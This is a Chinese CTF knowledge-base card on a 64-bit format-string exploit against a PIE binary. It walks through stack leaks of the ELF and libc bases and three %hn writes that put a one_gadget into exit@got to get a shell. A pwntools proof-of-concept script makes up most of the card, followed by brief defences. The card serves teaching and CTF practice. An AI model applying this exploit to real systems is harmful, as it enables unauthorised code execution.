---
id: ctf-pwn-amd64-fmtstr-pie-libc-leak-onegadget-exit-got
title: 64 位格式化字符串 + PIE：%41$p 泄 main 低 12 位得 ELF 基址、%43$p 泄 __libc_start_main 得 libc，3 次 %hn 把 one_gadget 写进 exit@got
type: scenario
domain: ctf
path: ctf/pwn
technique: amd64-fmtstr-pie-libc-leak-onegadget-exit-got
tags:
- ctf
- pwn
- format-string
- amd64
- pie
- libc-leak
- one-gadget
- got-overwrite
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-19'
verification:
  verified_by: V1385
  verified_at: '2026-12-19T12:47:08+08:00'
  notes: 已对照原文 exp 与截图核对 %41/%43 偏移、0xa03 基址、one_gadget 0xf0897 与三次 %10 写 exit@got 一致；卡内无题名/平台名；dedup 仅命中自身；未实机复现
url: /docs/ctf/pwn/ctf-pwn-amd64-fmtstr-pie-libc-leak-onegadget-exit-got/
draft: false
kb_aliases:
- 64 位格式化字符串 PIE
- '%41$p 泄 PIE 基址'
- '%43$p 泄 libc'
- one_gadget exit@got
- 64 位 fmtstr 三次 %hn
---

## 一句话结论

64 位、PIE 的格式化字符串题：用 `%41$p` 读到 `main+74` 的地址（PIE 下低 12 位 0xa03 固定）→ 减 0xa03 得 ELF 基址；`%43$p` 读到 `__libc_start_main+240` → 减 240 再减符号偏移得 libc 基址；然后把 one_gadget 用三次 `%hn`（各写 2 字节）写进 `exit@got+elf_base`——64 位地址含 `\x00` 截断不能用 `fmtstr_payload`，只能把 8 字节地址贴在负载末尾、按 `%10$hn` 索引写；最后输入 `exit` 触发退出→one_gadget→shell。

## 原理

- **PIE 基址泄露**：`%41$p` 指向栈上保存的 `main+74`（偏移 0xa03，反汇编可见 `mov eax,0; pop rbp; retn` 位于 0xa03）。PIE 只随机页对齐以上的位，低 12 位不变 → `elf_base = leak - 0xa03`。
- **libc 泄露**：`%43$p` 指向 `__libc_start_main+240` → `libc_base = leak - 240 - libc.symbols['__libc_start_main']`。原文 libc-database 搜不到正确版本，只能拿题目给的 libc 算（并算 one_gadget 0xf0897 之类）。
- **64 位写 GOT**：`%10$hn` 把地址（贴在负载尾部）所在参数槽当成写目标；因为地址里 `\x00` 会被 printf 截断（48 位高位为 0），所以地址必须放最后；分 3 次写：低 2 字节写 `exit_got`、中 2 字节写 `exit_got+2`、高 2 字节写 `exit_got+4`。
- 三次负载统一格式：`b"a"*19 + b"%" + str(target_low16 - 19) + b"c" + b"%10$hn" + p64(exit_got + 2k)`（对齐使地址正好落在第 10 个参数）。
- 写完后 `sendline("exit")`，程序调 exit → 跳 one_gadget。

## 触发条件

- 64 位、PIE 开、Partial RELRO（exit@got 可写）、无 canary 亦可。
- 用户输入作 printf 格式串，且能反复输入（多次写）。
- 有匹配的 libc 文件算 one_gadget（或泄露 system）。

## 利用步骤

1. `sendline("%43$p")` 收 `__libc_start_main+240` → 算 libc_base。
2. `sendline("%41$p")` 收 main+74 → 算 elf_base。
3. 算 `exit_got = elf.got["exit"] + elf_base`、`one_gadget = libc_base + 0xf0897`。
4. 连发三段 `a*19 + %{..}c%10$hn + p64(exit_got+0/2/4)`，每段后 sleep。
5. `sendline("exit")` → interactive。

## PoC

```python
from pwn import *
elf = ELF("./chall")
libc = ELF("./libc-2.23.so.x86_64")
p.sendline("%43$p")
start = int(p.recvline(), 16) - 240
libc_base = start - libc.symbols["__libc_start_main"]
p.sendline("%41$p")
elf_base = int(p.recvline(), 16) - 0xa03
one_gadget = libc_base + 0xf0897
exit_got = elf.got["exit"] + elf_base

def w(addr, val):
    payload = b"a"*19 + b"%" + str((val & 0xffff) - 19).encode() + b"c%10$hn" + p64(addr)
    p.sendline(payload); sleep(1)

g = one_gadget
payload1 = b"a"*19 + b"%" + str(int(hex(g)[-4:], 16) - 19).encode() + b"c%10$hn" + p64(exit_got)
payload2 = b"a"*19 + b"%" + str(int(hex(g)[-8:-4], 16) - 19).encode() + b"c%10$hn" + p64(exit_got + 2)
payload3 = b"a"*19 + b"%" + str(int(hex(g)[-12:-8], 16) - 19).encode() + b"c%10$hn" + p64(exit_got + 4)
for x in (payload1, payload2, payload3):
    p.sendline(x); sleep(1)
p.sendline("exit")
p.interactive()
```

## 变体与关联

- 关联：[[binary-pwn-format-string-n-magic-overwrite-got-hijack-fmtstr-payload]]（32 位 fmtstr_payload 覆写 printf@got 为 system@plt 版）、[[ctf-pwn-fmtstr-bss-alloca-brute-pointer-chain-indirect-write]]（格式化串在 bss、栈布局随机时的指针链间接写）、[[ctf-pwn-unprintable-format-string-loop-ret2main-stack-pivot-onegadget]]。
- 变体：写 `system` 再配合 `scanf` 写 `/bin/sh` 到可写地址的方式；写 `__malloc_hook`/`__free_hook`；用 `%hhn` 单字节写。
- 边界：Full RELRO 阻止 GOT 写；低 12 位必须对应固定偏移；libc 版本必须匹配（否则算错 one_gadget/system）。

## 检测与防御

- 同 fmtstr 防御：`printf("%s", buf)`、Full RELRO、PIE + ASLR 全开。
